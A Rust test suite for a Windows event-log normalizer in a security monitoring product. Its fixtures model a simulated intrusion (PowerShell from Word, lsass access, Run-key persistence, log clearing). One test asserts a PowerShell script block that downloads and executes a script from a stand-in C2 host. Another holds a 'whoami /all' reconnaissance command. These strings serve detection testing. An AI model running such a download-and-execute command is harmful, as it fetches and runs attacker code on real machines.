//! Normalization of recorded-shape Windows events (tests/fixtures: event XML
//! as `EvtRender` writes it, Winlogbeat documents and NXLog records).

use std::path::Path;

use secops_core::Event;
use serde_json::{Map, Value, json};

use super::*;

fn fixture(rel: &str) -> String {
    let p = Path::new(env!("CARGO_MANIFEST_DIR"))
        .join("tests/fixtures")
        .join(rel);
    std::fs::read_to_string(&p).unwrap_or_else(|e| panic!("{}: {e}", p.display()))
}

/// The agent's path: XML, the raw `edr.winlog` event, then the server's normalization.
fn via_agent(xml: &str) -> Event {
    let we = parse_xml(xml).unwrap();
    let mut e = we.to_raw_event();
    assert_eq!(e.kind, RAW_KIND);
    assert!(normalize(&mut e));
    e
}

fn xml(name: &str) -> Event {
    via_agent(&fixture(&format!("xml/{name}.xml")))
}

fn check(e: &Event, kind: &str, action: &str, want: &[(&str, &str)]) {
    assert_eq!(
        (e.kind.as_str(), e.action.as_deref()),
        (kind, Some(action)),
        "{}",
        e.message
    );
    for (k, v) in want {
        assert_eq!(e.get(k).as_deref(), Some(*v), "{k} in {kind}/{action}");
    }
}

const PS: &str = "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe";
const PS_ID: &str = "8a7c5d1e1f2b67890a00000000002f00";

#[test]
fn the_xml_reader_keeps_system_event_data_and_user_data() {
    let we = parse_xml(&fixture("xml/sysmon-1.xml")).unwrap();
    assert_eq!(we.channel, channel::SYSMON);
    assert_eq!(we.provider, "Microsoft-Windows-Sysmon");
    assert_eq!(
        (we.event_id, we.record_id, we.process_id),
        (1, Some(1001), Some(3120))
    );
    assert_eq!(we.computer, "WS-FIN-07.corp.example");
    assert_eq!(we.user_sid.as_deref(), Some("S-1-5-18"));
    assert_eq!(we.data("ProcessId"), Some("6812"));
    assert_eq!(we.data("RuleName"), None, "a `-` says nothing");
    assert_eq!(
        we.time.map(rfc3339).as_deref(),
        Some("2026-12-15T09:14:03.552Z")
    );
    let cleared = parse_xml(&fixture("xml/security-1102.xml")).unwrap();
    assert_eq!(cleared.provider, "Microsoft-Windows-Eventlog");
    assert_eq!(cleared.data("SubjectUserName"), Some("admin.bob"));
    assert!(parse_xml("<NotAnEvent/>").is_err());
    assert!(parse_xml("<Event><System><EventID>x</EventID></System></Event>").is_err());
    assert!(parse_xml("<Event><System>").is_err());
    let unnamed = parse_xml(
        "<Event xmlns='http://schemas.microsoft.com/win/2004/08/events/event'><System><EventID>400</EventID><Channel>Windows PowerShell</Channel></System><EventData><Data>Available</Data><Data>None</Data></EventData></Event>",
    )
    .unwrap();
    assert_eq!(unnamed.data("param2"), Some("None"));
}

#[test]
fn sysmon_events_map_onto_the_linux_agent_kinds() {
    let e = xml("sysmon-1");
    check(
        &e,
        "edr.process",
        "process_start",
        &[
            ("process.entity_id", PS_ID),
            ("process.pid", "6812"),
            ("process.executable", PS),
            ("process", "powershell.exe"),
            (
                "process.parent.entity_id",
                "8a7c5d1e1f0067890900000000002f00",
            ),
            ("process.ppid", "5124"),
            ("process.parent.name", "WINWORD.EXE"),
            ("process.cwd", "C:\\Users\\alice\\Documents\\"),
            ("process.integrity_level", "Medium"),
            ("process.pe.original_file_name", "PowerShell.EXE"),
            (
                "process.hash.sha256",
                "de96a6e69944335375dc1ac238336066889d9ffc7d73628ef4fe1b1b160ab32c",
            ),
            ("process.pe.imphash", "741776aaccfc5b71ff59832dcdcace0f"),
            ("process.start", "2026-12-15T09:14:03.551Z"),
            ("user", "alice"),
            ("user.domain", "CORP"),
            ("user.qualified", "CORP\\alice"),
            ("event.code", "1"),
            ("host.name", "WS-FIN-07.corp.example"),
            ("winlog.channel", channel::SYSMON),
            ("winlog.record_id", "1001"),
            ("winlog.event_data.LogonId", "0xC0B2A1"),
        ],
    );
    assert!(
        e.message
            .starts_with("alice started powershell.exe -NoProfile")
    );

    let e = xml("sysmon-3");
    check(
        &e,
        "edr.network",
        "connection_open",
        &[
            ("src_ip", "10.20.30.41"),
            ("dst_ip", "203.0.113.50"),
            ("source.port", "50412"),
            ("destination.port", "443"),
            ("network.transport", "tcp"),
            ("network.direction", "outbound"),
            ("process.entity_id", PS_ID),
        ],
    );
    assert_eq!(
        e.get("network.community_id"),
        Some(secops_core::community_id(
            6,
            "10.20.30.41".parse().unwrap(),
            50412,
            "203.0.113.50".parse().unwrap(),
            443
        ))
    );

    check(
        &xml("sysmon-5"),
        "edr.process",
        "process_end",
        &[("process.entity_id", PS_ID)],
    );
    check(
        &xml("sysmon-7"),
        "edr.module",
        "image_load",
        &[
            ("file.path", "C:\\Windows\\System32\\samlib.dll"),
            ("module.name", "samlib.dll"),
            ("file.code_signature.signed", "true"),
            ("file.code_signature.subject_name", "Microsoft Windows"),
            ("process.entity_id", PS_ID),
        ],
    );
    check(
        &xml("sysmon-8"),
        "edr.process",
        "create_remote_thread",
        &[
            ("process.executable", PS),
            ("target.process.executable", "C:\\Windows\\explorer.exe"),
            ("target.process.pid", "4112"),
            ("thread.start_address", "0x00000207A1B20000"),
        ],
    );
    check(
        &xml("sysmon-10"),
        "edr.process",
        "process_access",
        &[
            ("process.entity_id", PS_ID),
            ("target.process.name", "lsass.exe"),
            (
                "target.process.entity_id",
                "8a7c5d1e000167890c00000000000600",
            ),
            ("process_access.granted_access", "0x1010"),
            ("target.process.user.qualified", "NT AUTHORITY\\SYSTEM"),
        ],
    );
    check(
        &xml("sysmon-11"),
        "edr.file",
        "file_create",
        &[
            (
                "file.path",
                "C:\\Users\\alice\\AppData\\Local\\Temp\\upd.exe",
            ),
            ("process.entity_id", PS_ID),
        ],
    );
    let run = "HKU\\S-1-5-21-1004336348-1177238915-682003330-1104\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run";
    check(
        &xml("sysmon-12"),
        "edr.registry",
        "registry_create",
        &[
            ("registry.path", run),
            ("registry.key", run),
            ("registry.hive", "HKU"),
        ],
    );
    check(
        &xml("sysmon-13"),
        "edr.registry",
        "registry_set",
        &[
            ("registry.key", run),
            ("registry.value", "Updater"),
            (
                "registry.data",
                "C:\\Users\\alice\\AppData\\Local\\Temp\\upd.exe",
            ),
        ],
    );
    check(
        &xml("sysmon-14"),
        "edr.registry",
        "registry_rename",
        &[(
            "registry.new_path",
            "HKLM\\SOFTWARE\\Classes\\CLSID\\{0A0B0C0D-0000-0000-0000-000000000002}",
        )],
    );
    check(
        &xml("sysmon-15"),
        "edr.file",
        "file_stream",
        &[
            (
                "file.path",
                "C:\\Users\\alice\\Downloads\\invoice.docm:Zone.Identifier",
            ),
            (
                "file.hash.sha256",
                "fedcba9876543210fedcba9876543210fedcba9876543210fedcba9876543210",
            ),
        ],
    );
    check(
        &xml("sysmon-17"),
        "edr.file",
        "pipe_create",
        &[
            ("pipe.name", "\\MSSE-1234-server"),
            ("file.path", "\\\\.\\pipe\\MSSE-1234-server"),
        ],
    );
    check(
        &xml("sysmon-18"),
        "edr.file",
        "pipe_connect",
        &[("pipe.name", "\\lsarpc")],
    );
    check(
        &xml("sysmon-22"),
        "edr.dns",
        "dns_query",
        &[
            ("dns.question.name", "c2.badcdn.example"),
            ("dns.response_code", "NOERROR"),
            ("dns.answers", "edge.badcdn.example,203.0.113.50"),
            ("process.entity_id", PS_ID),
        ],
    );
    for id in ["sysmon-23", "sysmon-26"] {
        check(
            &xml(id),
            "edr.file",
            "file_delete",
            &[("process.entity_id", PS_ID)],
        );
    }
    check(
        &xml("sysmon-24"),
        "edr.process",
        "clipboard_change",
        &[("clipboard.client", "user: CORP\\alice")],
    );
    check(
        &xml("sysmon-25"),
        "edr.process",
        "process_tampering",
        &[("process.tampering", "Image is replaced")],
    );
}

#[test]
fn security_events_map_onto_process_auth_and_account_kinds() {
    let e = xml("security-4688");
    let t = time::macros::datetime!(2026-12-15 09:14:03.5529871 UTC);
    check(
        &e,
        "edr.process",
        "process_start",
        &[
            ("process.pid", "6812"),
            ("process.ppid", "5124"),
            ("process.executable", PS),
            ("process.parent.name", "WINWORD.EXE"),
            ("process.integrity_level", "Medium"),
            ("user", "alice"),
            ("user.qualified", "CORP\\alice"),
            ("process.start", "2026-12-15T09:14:03.5529871Z"),
        ],
    );
    assert_eq!(
        e.get("process.entity_id"),
        Some(audit_entity_id("WS-FIN-07.corp.example", 6812, t))
    );
    // While Sysmon is collected, its event 1 is the process start of record.
    let mut dup = parse_xml(&fixture("xml/security-4688.xml"))
        .unwrap()
        .to_raw_event();
    dup.fields.insert(SYSMON_PRESENT.into(), "true".into());
    normalize(&mut dup);
    assert_eq!(
        (dup.kind.as_str(), dup.action.as_deref()),
        (RAW_KIND, Some("process_start_audit"))
    );

    check(
        &xml("security-4624"),
        "edr.auth",
        "login_success",
        &[
            ("user", "alice"),
            ("src_ip", "10.20.30.9"),
            ("auth.logon_type", "10"),
            ("auth.logon_type_name", "RemoteInteractive"),
            ("auth.method", "Negotiate"),
        ],
    );
    let f = xml("security-4625");
    check(
        &f,
        "edr.auth",
        "login_failure",
        &[
            ("user", "administrator"),
            ("src_ip", "198.51.100.23"),
            ("source.port", "51544"),
            ("auth.status", "0xc000006d"),
            ("auth.sub_status", "0xc000006a"),
            ("auth.logon_type_name", "Network"),
            ("source.domain", "KALI"),
        ],
    );
    assert_eq!(f.process, None, "a `-` process name is no process");
    check(
        &xml("security-4648"),
        "edr.auth",
        "explicit_credentials",
        &[
            ("user", "alice"),
            ("auth.target_user", "svc_backup"),
            ("auth.target_server", "FS01.corp.example"),
        ],
    );
    check(
        &xml("security-4672"),
        "edr.auth",
        "privileged_logon",
        &[("user", "admin.bob")],
    );
    check(
        &xml("security-4720"),
        "edr.account",
        "account_created",
        &[("user", "admin.bob"), ("user.target.name", "helpdesk2")],
    );
    for (id, group) in [
        ("security-4728", "Domain Admins"),
        ("security-4732", "Administrators"),
        ("security-4756", "Enterprise Admins"),
    ] {
        check(
            &xml(id),
            "edr.account",
            "group_member_added",
            &[
                ("group.name", group),
                ("user", "admin.bob"),
                (
                    "user.target.id",
                    "S-1-5-21-3000000000-1000000000-2000000000-1009",
                ),
            ],
        );
    }
    check(
        &xml("security-4697"),
        "edr.service",
        "service_install",
        &[
            ("service.name", "UpdSvc"),
            ("service.executable", "C:\\Users\\Public\\upd.exe -svc"),
        ],
    );
    check(
        &xml("security-4698"),
        "edr.task",
        "task_create",
        &[
            ("task.name", "\\OneDrive Updater"),
            (
                "task.command",
                "C:\\Users\\alice\\AppData\\Local\\Temp\\upd.exe",
            ),
            ("task.arguments", "-q"),
        ],
    );
    let c = xml("security-1102");
    check(
        &c,
        "edr.audit",
        "log_cleared",
        &[("user", "admin.bob"), ("audit.log", "Security")],
    );
}

#[test]
fn system_powershell_and_defender_events_get_their_own_kinds() {
    check(
        &xml("system-7045"),
        "edr.service",
        "service_install",
        &[
            ("service.name", "UpdSvc"),
            ("service.account", "LocalSystem"),
            ("service.start_type", "auto start"),
        ],
    );
    check(
        &xml("system-104"),
        "edr.audit",
        "log_cleared",
        &[("audit.log", "System"), ("user", "admin.bob")],
    );
    check(
        &xml("powershell-4104"),
        "edr.script",
        "script_block",
        &[(
            "powershell.script_block.text",
            "IEX (New-Object Net.WebClient).DownloadString('https://c2.badcdn.example/a.ps1')",
        )],
    );
    check(
        &xml("powershell-4103"),
        "edr.script",
        "module_log",
        &[
            ("powershell.command.name", "Invoke-Expression"),
            ("user", "alice"),
        ],
    );
    let d = xml("defender-1116");
    check(
        &d,
        "edr.detection",
        "detection",
        &[
            ("detection.name", "defender"),
            ("threat.name", "Trojan:Win32/Meterpreter.O"),
            (
                "file.path",
                "C:\\Users\\alice\\AppData\\Local\\Temp\\upd.exe",
            ),
            ("detection.severity", "critical"),
        ],
    );
    assert_eq!(d.severity, secops_core::Severity::Critical);
    check(&xml("defender-5001"), "edr.audit", "defender_disabled", &[]);
}

/// The fields a normalized event is judged by.
fn essence(e: &Event) -> Vec<(String, Option<String>)> {
    let mut keys: Vec<&String> = e
        .fields
        .keys()
        .filter(|k| {
            !k.starts_with("winlog.")
                && !k.starts_with("agent.")
                && !matches!(k.as_str(), "collector.id" | "event.provider" | "@timestamp")
        })
        .collect();
    keys.sort();
    let mut out: Vec<(String, Option<String>)> = keys
        .into_iter()
        .map(|k| (k.clone(), e.fields.get(k).cloned()))
        .collect();
    for k in [
        "kind", "action", "user", "src_ip", "dst_ip", "process", "host",
    ] {
        out.push((k.to_owned(), e.get(k)));
    }
    out.push(("time".into(), e.get("time")));
    out
}

/// A Winlogbeat document carrying the same event.
fn as_winlogbeat(we: &WinEvent) -> Value {
    let data: Map<String, Value> = we
        .data
        .iter()
        .map(|(k, v)| (k.clone(), Value::String(v.clone())))
        .collect();
    json!({
        "@timestamp": we.time.map(rfc3339),
        "agent": {"type": "winlogbeat", "id": "0d0e0f00-0000-4000-8000-000000000000"},
        "host": {"name": we.computer},
        "winlog": {
            "channel": we.channel,
            "provider_name": we.provider,
            "computer_name": we.computer,
            "event_id": we.event_id.to_string(),
            "record_id": we.record_id,
            "process": {"pid": we.process_id, "thread": {"id": we.thread_id}},
            "user": {"identifier": we.user_sid},
            "event_data": data,
        }
    })
}

#[test]
fn every_fixture_normalizes_the_same_from_xml_winlogbeat_and_nxlog() {
    let dir = Path::new(env!("CARGO_MANIFEST_DIR")).join("tests/fixtures/xml");
    let mut n = 0;
    for entry in std::fs::read_dir(&dir).unwrap() {
        let path = entry.unwrap().path();
        let text = std::fs::read_to_string(&path).unwrap();
        let we = parse_xml(&text).unwrap();
        let agent = via_agent(&text);
        assert_ne!(
            agent.action.as_deref(),
            Some("winlog"),
            "{} has a mapping",
            path.display()
        );

        // Winlogbeat over HTTP ingest: the document as a whole ...
        let doc = as_winlogbeat(&we);
        let from_doc = from_json(doc.as_object().unwrap()).unwrap();
        let mut beat = Event::new("http", "unknown", "");
        apply(&from_doc, &mut beat);
        assert_eq!(essence(&beat), essence(&agent), "{}", path.display());
        // ... and flattened into fields the way ingest stores unknown keys.
        let mut flat = Event::new("http", "{\"name\":\"x\"}", "");
        flat_into(&mut flat, "", &doc);
        assert!(normalize(&mut flat));
        assert_eq!(essence(&flat), essence(&agent), "{}", path.display());
        assert_eq!(
            flat.get("collector.id").as_deref(),
            Some("0d0e0f00-0000-4000-8000-000000000000")
        );

        // NXLog: event data at the top level beside its own keys.
        let mut nx = Map::new();
        for (k, v) in &we.data {
            nx.insert(k.clone(), Value::String(v.clone()));
        }
        nx.insert("EventID".into(), json!(we.event_id));
        nx.insert("Channel".into(), json!(we.channel));
        nx.insert("SourceName".into(), json!(we.provider));
        nx.insert("Hostname".into(), json!(we.computer));
        if let Some(t) = we.time {
            nx.insert("EventTimeUTC".into(), json!(rfc3339(t)));
        }
        if let Some(r) = we.record_id {
            nx.insert("RecordNumber".into(), json!(r));
        }
        if let Some(sid) = &we.user_sid {
            nx.insert("UserID".into(), json!(sid));
        }
        let from_nx = from_json_text(&Value::Object(nx.clone()).to_string()).unwrap();
        let mut nxe = Event::new("syslog", "", "");
        apply(&from_nx, &mut nxe);
        assert_eq!(essence(&nxe), essence(&agent), "{}", path.display());
        let mut nx_flat = Event::new("gelf", "WS-FIN-07", "");
        for (k, v) in &nx {
            let text = match v {
                Value::String(s) => s.clone(),
                other => other.to_string(),
            };
            nx_flat.fields.insert(k.clone(), text);
        }
        assert!(normalize(&mut nx_flat));
        assert!(
            !nx_flat.fields.contains_key("EventID"),
            "flat NXLog keys move under winlog.*"
        );
        let (a, b) = (essence(&nx_flat), essence(&agent));
        assert_eq!(
            a.iter().filter(|(k, _)| k != "host").collect::<Vec<_>>(),
            b.iter().filter(|(k, _)| k != "host").collect::<Vec<_>>(),
            "{}",
            path.display()
        );
        n += 1;
    }
    assert!(n >= 36, "{n} fixtures");
}

/// What HTTP ingest does to nested keys.
fn flat_into(ev: &mut Event, prefix: &str, v: &Value) {
    match v {
        Value::Object(m) => {
            for (k, c) in m {
                let key = if prefix.is_empty() {
                    k.clone()
                } else {
                    format!("{prefix}.{k}")
                };
                flat_into(ev, &key, c);
            }
        }
        Value::Null => {}
        Value::String(s) => {
            ev.fields.insert(prefix.to_owned(), s.clone());
        }
        other => {
            ev.fields.insert(prefix.to_owned(), other.to_string());
        }
    }
}

#[test]
fn recorded_winlogbeat_and_nxlog_documents_normalize() {
    let doc: Value = serde_json::from_str(&fixture("json/winlogbeat-sysmon-1.json")).unwrap();
    let we = from_json(doc.as_object().unwrap()).unwrap();
    let mut e = Event::new("http", "unknown", "");
    apply(&we, &mut e);
    check(
        &e,
        "edr.process",
        "process_start",
        &[
            ("process.entity_id", PS_ID),
            ("process.parent.name", "WINWORD.EXE"),
            ("host", "WS-FIN-07.corp.example"),
            ("time", "2026-12-15T09:14:03.552Z"),
        ],
    );

    let doc: Value = serde_json::from_str(&fixture("json/winlogbeat-security-4625.json")).unwrap();
    let mut e = Event::new("http", "unknown", "");
    apply(&from_json(doc.as_object().unwrap()).unwrap(), &mut e);
    check(
        &e,
        "edr.auth",
        "login_failure",
        &[("user", "administrator"), ("src_ip", "198.51.100.23")],
    );

    let mut e = Event::new("syslog", "fw", "");
    apply(
        &from_json_text(&fixture("json/nxlog-security-4688.json")).unwrap(),
        &mut e,
    );
    check(
        &e,
        "edr.process",
        "process_start",
        &[
            ("process.executable", "C:\\Windows\\System32\\cmd.exe"),
            ("process.command_line", "cmd.exe /c whoami /all"),
            ("process.ppid", "5124"),
            ("user", "alice"),
            ("time", "2026-12-15T09:14:03Z"),
        ],
    );
    assert_eq!(e.host, "fw", "a known host stays");

    let mut e = Event::new("syslog", "", "");
    apply(
        &from_json_text(&fixture("json/nxlog-sysmon-3.json")).unwrap(),
        &mut e,
    );
    check(
        &e,
        "edr.network",
        "connection_open",
        &[("dst_ip", "203.0.113.50"), ("process.entity_id", PS_ID)],
    );
    let mut e = Event::new("syslog", "", "");
    apply(
        &from_json_text(&fixture("json/nxlog-system-7045.json")).unwrap(),
        &mut e,
    );
    check(
        &e,
        "edr.service",
        "service_install",
        &[("service.name", "UpdSvc")],
    );
    assert!(from_json_text("{\"msg\": \"hello\"}").is_none());
    assert!(from_json_text("not json").is_none());
}

#[test]
fn entity_ids_are_32_hex() {
    assert_eq!(
        guid_entity_id("{8A7C5D1E-1F2B-6789-0A00-000000002F00}").as_deref(),
        Some(PS_ID)
    );
    assert_eq!(
        guid_entity_id("{00000000-0000-0000-0000-000000000000}"),
        None
    );
    assert_eq!(guid_entity_id("nope"), None);
    let t = time::macros::datetime!(2026-12-15 09:00 UTC);
    let a = audit_entity_id("PC1", 100, t);
    assert_eq!(a.len(), 32);
    assert_eq!(
        a,
        audit_entity_id("pc1", 100, t),
        "computer case does not matter"
    );
    assert_ne!(
        a,
        audit_entity_id("PC1", 100, t + time::Duration::nanoseconds(100))
    );
}

#[test]
fn unknown_events_stay_winlog_with_the_original_kept() {
    let mut e = Event::new("http", "unknown", "");
    let we = WinEvent {
        channel: "Application".into(),
        provider: "MsiInstaller".into(),
        event_id: 11707,
        computer: "PC2".into(),
        data: [(
            "param1".to_owned(),
            "Product: 7-Zip -- Installation completed successfully.".to_owned(),
        )]
        .into_iter()
        .collect(),
        ..WinEvent::default()
    };
    apply(&we, &mut e);
    check(
        &e,
        RAW_KIND,
        "winlog",
        &[
            ("event.code", "11707"),
            ("winlog.provider", "MsiInstaller"),
            ("host", "PC2"),
            ("host.os.type", "windows"),
        ],
    );
    let mut plain = Event::new("syslog", "h", "hello");
    assert!(!normalize(&mut plain));
    assert_eq!(plain.kind, "unknown");
}
